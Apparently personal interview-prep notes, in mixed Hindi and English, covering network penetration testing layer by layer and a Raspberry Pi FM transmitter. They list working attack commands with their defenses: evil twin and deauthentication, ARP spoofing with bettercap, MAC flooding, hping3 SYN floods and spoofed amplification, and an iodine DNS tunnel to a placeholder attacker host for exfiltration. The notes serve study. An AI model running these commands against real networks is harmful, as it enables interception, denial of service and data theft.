# 🌐 14 — NETWORK LEVEL HACKING: OSI EACH LAYER PENETRATION TESTING + Pi FM
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

# PART 1: NETWORK LEVEL HACKING — COMPLETE FRAMEWORK

## 🎯 PENETRATION TESTING METHODOLOGY (Network)

```
┌─────────────────────────────────────────────┐
│  1. RECONNAISSANCE (Passive + Active)       │
│     Kya hai target pe? Information gather   │
├─────────────────────────────────────────────┤
│  2. SCANNING & ENUMERATION                  │
│     Nmap, Nessus, Nikto — vulnerabilities   │
├─────────────────────────────────────────────┤
│  3. VULNERABILITY ASSESSMENT                │
│     Kaunsi vulnerabilities exploitable hain?│
├─────────────────────────────────────────────┤
│  4. EXPLOITATION                            │
│     Metasploit, manual exploits             │
├─────────────────────────────────────────────┤
│  5. POST-EXPLOITATION                       │
│     Pivot, persistence, data exfil          │
├─────────────────────────────────────────────┤
│  6. REPORTING                               │
│     CWE mapping, remediation               │
└─────────────────────────────────────────────┘
```

---

# PART 2: OSI MODEL — HAR LAYER PE PENETRATION TESTING

## 🏗️ LAYER 1 — PHYSICAL LAYER

### Kya Hai?
Actual physical transmission medium — cables, radio waves, fiber optics, electrical signals.

### Layer 1 Pe Kya Kya Possible Hai:

#### 1. Physical Eavesdropping (Cable Tapping):
```
Ethernet cable pe vampire tap lagao
→ Signal copy karo bina connection interrupt kiye
→ Wireshark se analyse karo

Real scenario: Data center mein physical access → cable tap
Detection: Very difficult (no software signature)
Defense: Physical security (locked rooms, cameras, cable shielding)
```

#### 2. Evil Twin WiFi AP:
```bash
# Tools: hostapd, airbase-ng

# Step 1: Network interface monitor mode
airmon-ng start wlan0
# → wlan0mon create hoga

# Step 2: Legitimate AP ki information scan karo
airodump-ng wlan0mon
# Note: SSID, BSSID, Channel, Security

# Step 3: Fake AP create karo (same SSID)
airbase-ng -e "TargetWiFi" -c 6 wlan0mon
# -e = SSID (same as target)
# -c = Channel

# Step 4: DHCP server setup on fake AP
# → Clients connect karte hain → Traffic intercept!

# More automated: hostapd-wpe (WPA Enterprise Evil Twin)
```

#### 3. Deauthentication Attack:
```bash
# 802.11 management frames unprotected hain → forge possible!
aireplay-ng --deauth 0 -a [AP_BSSID] wlan0mon
# 0 = infinite deauth packets
# Result: Clients disconnect hote rahenge!
# WPA3 = Protected Management Frames → deauth attack stopped
```

#### 4. Signal Jamming:
```
WiFi jammer → same frequency pe noise
→ All WiFi communication disrupted in area
⚠️ ILLEGAL in India — sirf authorized testing mein
```

#### 5. Physical Hardware Attacks (IoT Specific):
```
- UART/JTAG physical probe attach karo
- Fault injection (voltage glitching via power pins)
- Side-channel attacks (electromagnetic emissions measure karo)
- Cold boot attack (frozen RAM chips extract karo)
```

### Layer 1 Defense:
- Physical security (locked server rooms, badge access)
- Cable shielding (STP — Shielded Twisted Pair)
- WPA3 (Protected Management Frames)
- Physical tamper detection

---

## 🔗 LAYER 2 — DATA LINK LAYER

### Kya Hai?
MAC addressing, frames, switches, VLANs — same network segment communication.

### Layer 2 Attacks:

#### 1. ARP Spoofing / ARP Poisoning:
```bash
# ARP kya karta hai?
# IP → MAC resolve karta hai
# "Kaun 192.168.1.1 hai?" → "Main hun! AA:BB:CC:DD:EE:FF"
# Problem: ARP stateless hai — koi verification nahi!

# Attack:
arpspoof -i eth0 -t victim_ip gateway_ip
# "-t victim" ko batao "Gateway ka MAC mera hai"

arpspoof -i eth0 -t gateway_ip victim_ip
# Gateway ko batao "Victim ka MAC mera hai"

# Result: Victim ↔ Attacker ↔ Gateway (MITM!)
# Wireshark se sab traffic capture karo
# Credentials, cookies, session tokens — sab visible!

# Automated: bettercap
bettercap -iface eth0
> net.probe on
> arp.spoof on
> net.sniff on
```

#### 2. MAC Flooding:
```bash
# Switch CAM table ki capacity ~8000 entries
# Agar CAM full ho jaaye → switch hub mode mein → broadcast all!

# Tool: macof
macof -i eth0
# Lakho fake MAC addresses flood karo
# Switch overwhelmed → Failopen mode (broadcast all traffic)
# Sab devices ka traffic sab ko milne lagega!

# Wireshark = sab ki traffic visible
```

#### 3. VLAN Hopping:
```
Switch Access Port: Ek VLAN ke liye (normal devices)
Switch Trunk Port: Multiple VLANs ke liye (switch-to-switch)

Attack Method 1: Double Tagging
  Packet mein do VLAN tags lagao (outer + inner)
  First switch outer tag strip karta hai
  Second switch inner tag pe route karta hai → wrong VLAN!

Attack Method 2: Switch Spoofing
  Attacker apne port ko trunk port mein negotiate karo (DTP exploit)
  → Sabhi VLANs ka traffic access!

Defense: DTP disable karo, default VLAN 1 use mat karo
```

#### 4. STP (Spanning Tree Protocol) Manipulation:
```
STP network mein loops prevent karta hai — Root Bridge choose karta hai
Attack: Apna device Root Bridge bana lo (lowest Bridge Priority)
        → STP topology change → Traffic reroute through attacker
        
Tool: Yersinia
yersinia stp -attack 1
```

#### 5. DHCP Starvation + Rogue DHCP:
```bash
# Step 1: DHCP Starvation
# Saare available IPs "lease" kar lo fake requests se
# Legitimate clients ko IP nahi milta
dhcpstarv eth0

# Step 2: Rogue DHCP Server
# Apna DHCP server start karo
# Clients connect hain → apni settings do (gateway = attacker IP)
# → MITM!
```

### Layer 2 Defense:
- Dynamic ARP Inspection (DAI) on managed switches
- Port Security (MAC limiting)
- DHCP Snooping (sirf authorized DHCP servers)
- VLAN segmentation properly configure karo

---

## 🌐 LAYER 3 — NETWORK LAYER

### Kya Hai?
IP addressing, routing, ICMP — different networks ke beech communication.

### Layer 3 Attacks:

#### 1. IP Spoofing:
```bash
# Source IP fake karo → blind attack
# (Response original IP pe jaayega)
hping3 -S --spoof 10.10.10.1 192.168.1.1 -p 80
# -S = SYN
# --spoof = fake source IP

# Use case: DDoS, SMURF attack, bypass IP-based access control
```

#### 2. ICMP Attacks:

**Ping of Death:**
```
Oversized ICMP packet (>65535 bytes)
Old systems crash/freeze
Fragmented karo → receiver reassemble kare → buffer overflow
```

**Smurf Attack:**
```
Broadcast address pe spoofed ping request
Source IP = victim ka IP
→ Sare network devices victim ko reply karte hain → DDoS!
```

**ICMP Redirect:**
```
Router victim ko "Better route via attacker" batata hai (fake)
→ Victim apna traffic attacker ke through route karta hai
→ MITM!
```

#### 3. BGP Hijacking:
```
BGP (Border Gateway Protocol) = Internet routing protocol
ISP level attack

Attacker ISP: "192.168.0.0/16 mera network hai" → BGP announce
Other routers believe karte hain (no authentication in BGP v4)
→ Traffic hijack at Internet level!

Real-world: Pakistan Telecom hijacked YouTube traffic (2008)
            Amazon Route 53 hijacking for cryptocurrency theft (2018)
```

#### 4. OSPF/RIP Injection:
```
Internal routing protocols mein fake routes inject karo
→ Network traffic reroute
Tool: Loki (routing protocol attacker)
```

### Layer 3 Defense:
- uRPF (Unicast Reverse Path Forwarding) — IP spoofing prevent
- BGP authentication (MD5 password, newer: RPKI)
- OSPF MD5 authentication
- Firewall with proper ACLs

---

## 🚢 LAYER 4 — TRANSPORT LAYER

### Kya Hai?
TCP, UDP, Ports — end-to-end communication.

### Layer 4 Attacks:

#### 1. TCP SYN Flood (DoS):
```
Normal TCP:
Client → SYN → Server (half-open connection)
Client ← SYN-ACK ← Server
Client → ACK → Server (complete!)

Attack:
Attacker → millions of SYN packets (fake IP) → Server
Server SYN-ACK bhejta hai, ACK kabhi nahi aata
Server's connection table → FULL (SYN backlog exhausted)
Server legitimate connections accept nahi kar sakta → DoS!

Tool: hping3
hping3 -S --flood --rand-source 192.168.1.1 -p 80
```

#### 2. Port Scanning (Nmap — already covered):
```bash
nmap -sS -p- 192.168.1.1    # SYN scan all ports
```

#### 3. TCP Session Hijacking:
```
TCP sequence numbers predict karo
Session mein inject karo (old attack — modern TCP random seq)
Modern: Cookie theft se session hijack (more practical)
```

#### 4. UDP Amplification DDoS:
```
Small request → Large response
Source IP = victim ka IP (spoofed)
→ Large response victim ke paas jaata hai

DNS Amplification: 64 byte request → 3000 byte response (46x)
NTP Amplification: monlist command → 206 NTP peers list (556x)
SSDP/UPnP: 110 byte request → 1900 byte response (17x)

Attack:
hping3 --udp -s 53 --spoof victim_ip dns_server_ip
→ DNS server victim ko flood karta hai with large responses
```

#### 5. Man-in-the-Middle (Active L4):
```
Combined with L2 ARP spoofing:
arpspoof + sslstrip + Wireshark = MITM setup
→ Credentials intercept karo
```

### Layer 4 Defense:
- SYN Cookies (SYN Flood mitigation)
- Rate limiting per IP
- Stateful firewall (invalid TCP states reject)
- DDoS protection services (Cloudflare, AWS Shield)

---

## 🔒 LAYER 5 — SESSION LAYER

### Layer 5 Attacks:

#### Session Fixation:
```
Step 1: Attacker gets unauthenticated session ID from server
Step 2: Victim pe ye session ID force karo (URL parameter, cookie inject)
Step 3: Victim login karta hai → Server same session ID authenticate karta hai
Step 4: Attacker ke paas same valid session ID → Victim's session access!

Fix: Login ke baad always new session ID generate karo
```

#### Session Hijacking:
```
Cookie steal karo (XSS, MITM, network sniff)
→ Same cookie use karo → Victim ki session access!

Attack chain:
1. HTTP pe traffic intercept (ARP spoof + Wireshark)
2. Session cookie extract karo
3. Burp/browser mein cookie inject karo
4. Victim's account access!
```

---

## 🎨 LAYER 6 — PRESENTATION LAYER

### Layer 6 Attacks:

#### SSL Stripping:
```
HTTPS → HTTP downgrade attack

Setup: ARP spoof → MITM → sslstrip tool
Client HTTPS request intercept → HTTP mein convert → Server se HTTPS
→ Client HTTP pe communicate karta hai → Attacker sab decrypt kar ke padh sakta hai!

Tool: sslstrip, bettercap
bettercap> hstshijack.targets example.com  (HSTS bypass attempt)

Defense: HSTS (HTTP Strict Transport Security)
         "Always use HTTPS for this domain — for 1 year"
         Browser refuse karega HTTP se connect karne se
```

#### Weak Cipher Attacks:
```
Old TLS versions weak ciphers support karte hain:
  RC4 — broken
  DES — broken (SWEET32 attack)
  Export-grade encryption (40-bit) — FREAK, LOGJAM attacks
  SSLv3 — POODLE attack
  TLS 1.0/1.1 — deprecated

Scan:
nmap --script=ssl-enum-ciphers 192.168.1.1
sslscan 192.168.1.1

Defense: TLS 1.3 only, strong cipher suites
```

---

## 📱 LAYER 7 — APPLICATION LAYER

### Layer 7 Attacks:

#### HTTP Flood (DDoS):
```bash
# Legitimate-looking GET requests flood karo
# Layer 7 specific → CDNs/WAFs bypass possible

Tool: HULK, SlowLoris, GoldenEye

SlowLoris — unique attack:
  HTTP request headers slowly bhejo (never complete)
  Server connection open rakhta hai waiting for rest of request
  → Connection pool exhaust → DoS

hping3 --flood -p 80 -S 192.168.1.1  # Basic flood
```

#### DNS Attacks:
```bash
# DNS Spoofing (Cache Poisoning)
# DNS server ki cache mein fake record inject karo
# → All users who query that server → wrong IP!

# Classic Kaminsky Attack:
# Attacker floods DNS server with responses with guessed transaction ID
# One matches → Cache poisoned!

# Defense: DNSSEC (DNS Security Extensions)
# Response digitally signed → Tampering detect hoga

# DNS Tunneling (Data Exfil):
# Data DNS queries mein encode karo → Firewall bypass!
# exfiltrated.data.attacker.com → DNS A record query

# Tool: iodine (DNS tunnel)
iodined -f -c -P password 192.168.0.1 tun.attacker.com  # Server
iodine -f -P password tun.attacker.com                   # Client
```

#### SQL Injection, XSS, etc (already covered in File 04)

---

# PART 3: Pi FM — RASPBERRY PI FM TRANSMITTER

## 📻 Pi FM KYA HAI?

**Pi FM** = Raspberry Pi se FM radio signal transmit karna — sirf ek wire lagao GPIO pin 4 pe (antenna ki jagah)!

### Kaise Kaam Karta Hai?

```
Raspberry Pi GPIO Pin 4
    ↓
GPIO ke clock signal ko FM frequency pe modulate karo
(Software: PiFM / rpitx software)
    ↓
GPIO pin se weak RF signal emit hoti hai
    ↓
Nearby FM radio pe tune karo → Audio sunai deta hai!
```

### Technical Details:
```
Raspberry Pi ka GPIO → 100 MHz bandwidth PWM generate kar sakta hai
FM radio band = 87.5 MHz to 108 MHz
PiFM software GPIO pin ko exactly FM frequency pe toggle karta hai

Pin 4 → short wire 30-40cm (antenna)
Range: ~50 meters (Raspberry Pi power level pe)
Audio: WAV file ya live microphone input
```

### Commands:
```bash
# PiFM install
git clone https://github.com/markondej/fm_transmitter
cd fm_transmitter
make

# Transmit a WAV file at 100.1 MHz
sudo ./fm_transmitter -f 100.1 audio.wav

# rpitx (more powerful alternative)
sudo apt install rpitx
rpitx -m FM -i audio.wav -f 100100  # 100.1 MHz in kHz
```

### Security Relevance of Pi FM:

```
Rogue FM Transmitter:
  - Security cameras, baby monitors, some IoT devices RF use karte hain
  - Unauthorized FM signals legitimate communications disrupt kar sakte hain
  - Aviation aur emergency services pe interference → ILLEGAL and DANGEROUS

Legal Status in India:
  Unauthorized radio transmission = ILLEGAL under:
  - Indian Wireless Telegraphy Act, 1933
  - Indian Telegraph Act, 1885
  - Telecom Regulatory Authority of India (TRAI) regulations

Authorized Use:
  - Home environment, testing (very short range)
  - TRAI se license leke (proper FM broadcasting)
```

### Pi FM as Security Tool:
```
SDR (Software Defined Radio) Security Testing:
  - HackRF, RTL-SDR se signals capture karo
  - rpitx se signals transmit karo (jamming/spoofing — only in authorized lab)

IoT RF Security Testing:
  - 433 MHz IoT signals (garage doors, car fobs) replay attacks
  - Flipper Zero = Same concept (commercial product)
  - Capture signal → Replay → Unlock!
```

---

## 🛠️ COMPLETE NETWORK PENTESTING TOOLKIT

### By Layer:

| Layer | Tools | Use |
|-------|-------|-----|
| L1 Physical | Rubber Ducky, Bash Bunny, USBKill | Physical access |
| L2 Data Link | Arpspoof, Bettercap, Macof, Yersinia | ARP, VLAN, STP |
| L3 Network | Hping3, Scapy, Nmap, Metasploit | IP attacks, scanning |
| L4 Transport | Nmap, Netcat, Hping3 | Port scan, floods |
| L5 Session | Burp Suite, Sqlmap | Session attacks |
| L6 Presentation | Sslstrip, Sslscan, Testssl.sh | SSL/TLS attacks |
| L7 Application | Burp Suite, Nikto, SQLmap, wfuzz | Web attacks |

---

## ❓ INTERVIEW QUESTIONS

**Q1: Layer 2 pe ARP Spoofing kaise karte hain aur defend kaise karte hain?**
> A: ARP Spoofing mein arpspoof ya bettercap tool se victim ko fake ARP reply bhejte hain — "Gateway ka MAC address mera hai." Victim ka traffic attacker ke through jaata hai (MITM). Defense: Managed switches pe Dynamic ARP Inspection (DAI) enable karo — switch DHCP snooping table se IP-MAC verify karta hai.

**Q2: SYN Flood attack kya hai aur server side defence kya hai?**
> A: SYN Flood mein attacker lakho SYN packets bhejta hai (fake source IPs se). Server har SYN ke liye half-open connection maintain karta hai — SYN backlog table full ho jaata hai — legitimate connections reject hone lagte hain (DoS). Defense: SYN Cookies — server state store nahi karta, cookie calculate karta hai mathematically.

**Q3: SSL Stripping kya hai aur HSTS kyun effective hai?**
> A: SSL Stripping mein MITM attacker client ki HTTPS request ko HTTP mein downgrade kar deta hai — client plaintext communicate karta hai. HSTS (HTTP Strict Transport Security) header browser ko instruct karta hai — "Ye domain hamesha sirf HTTPS pe connect karo for next 1 year." Browser directly HTTPS use karta hai, HTTP attempt hi nahi karta — SSL stripping fail!

**Q4: DNS Tunneling kya hai aur detect kaise karte hain?**
> A: DNS Tunneling mein data DNS query mein encode kiya jaata hai — firewall bypass karne ke liye (DNS traffic usually allowed). Data subdomains mein encoded hota hai — `exfil_data.attacker.com`. Detection: DNS query length unusual (DNS names normally short), high-frequency queries to same domain, unusual character patterns in subdomains, DNS traffic baseline se deviation.

**Q5: Pi FM kya hai aur security context mein kaise relevant hai?**
> A: Pi FM Raspberry Pi ke GPIO pin ko FM transmitter ki tarah use karta hai — software se FM signals generate karte hain. Security context mein — unauthorized RF transmission IoT devices interfere kar sakta hai, RF replay attacks (433 MHz garage door cloning) isi principle pe kaam karte hain. India mein unauthorized transmission Wireless Telegraphy Act ke under illegal hai.

**Q6: Aapne network penetration testing kaise ki internship mein?**
> A: Vapco Engineers pe 50+ endpoints assess kiye. Methodology: Nmap se network discovery aur port scanning, service version enumeration, Nessus/manual vulnerability identification, critical vulnerabilities test kiye (default credentials, Telnet access, unpatched services), Wireshark se traffic capture. Report mein CVSS scores, CWE mapping, aur actionable remediation steps diye.

---
*File 14 — Network Level Hacking + OSI Layer Penetration Testing + Pi FM Complete ✅*
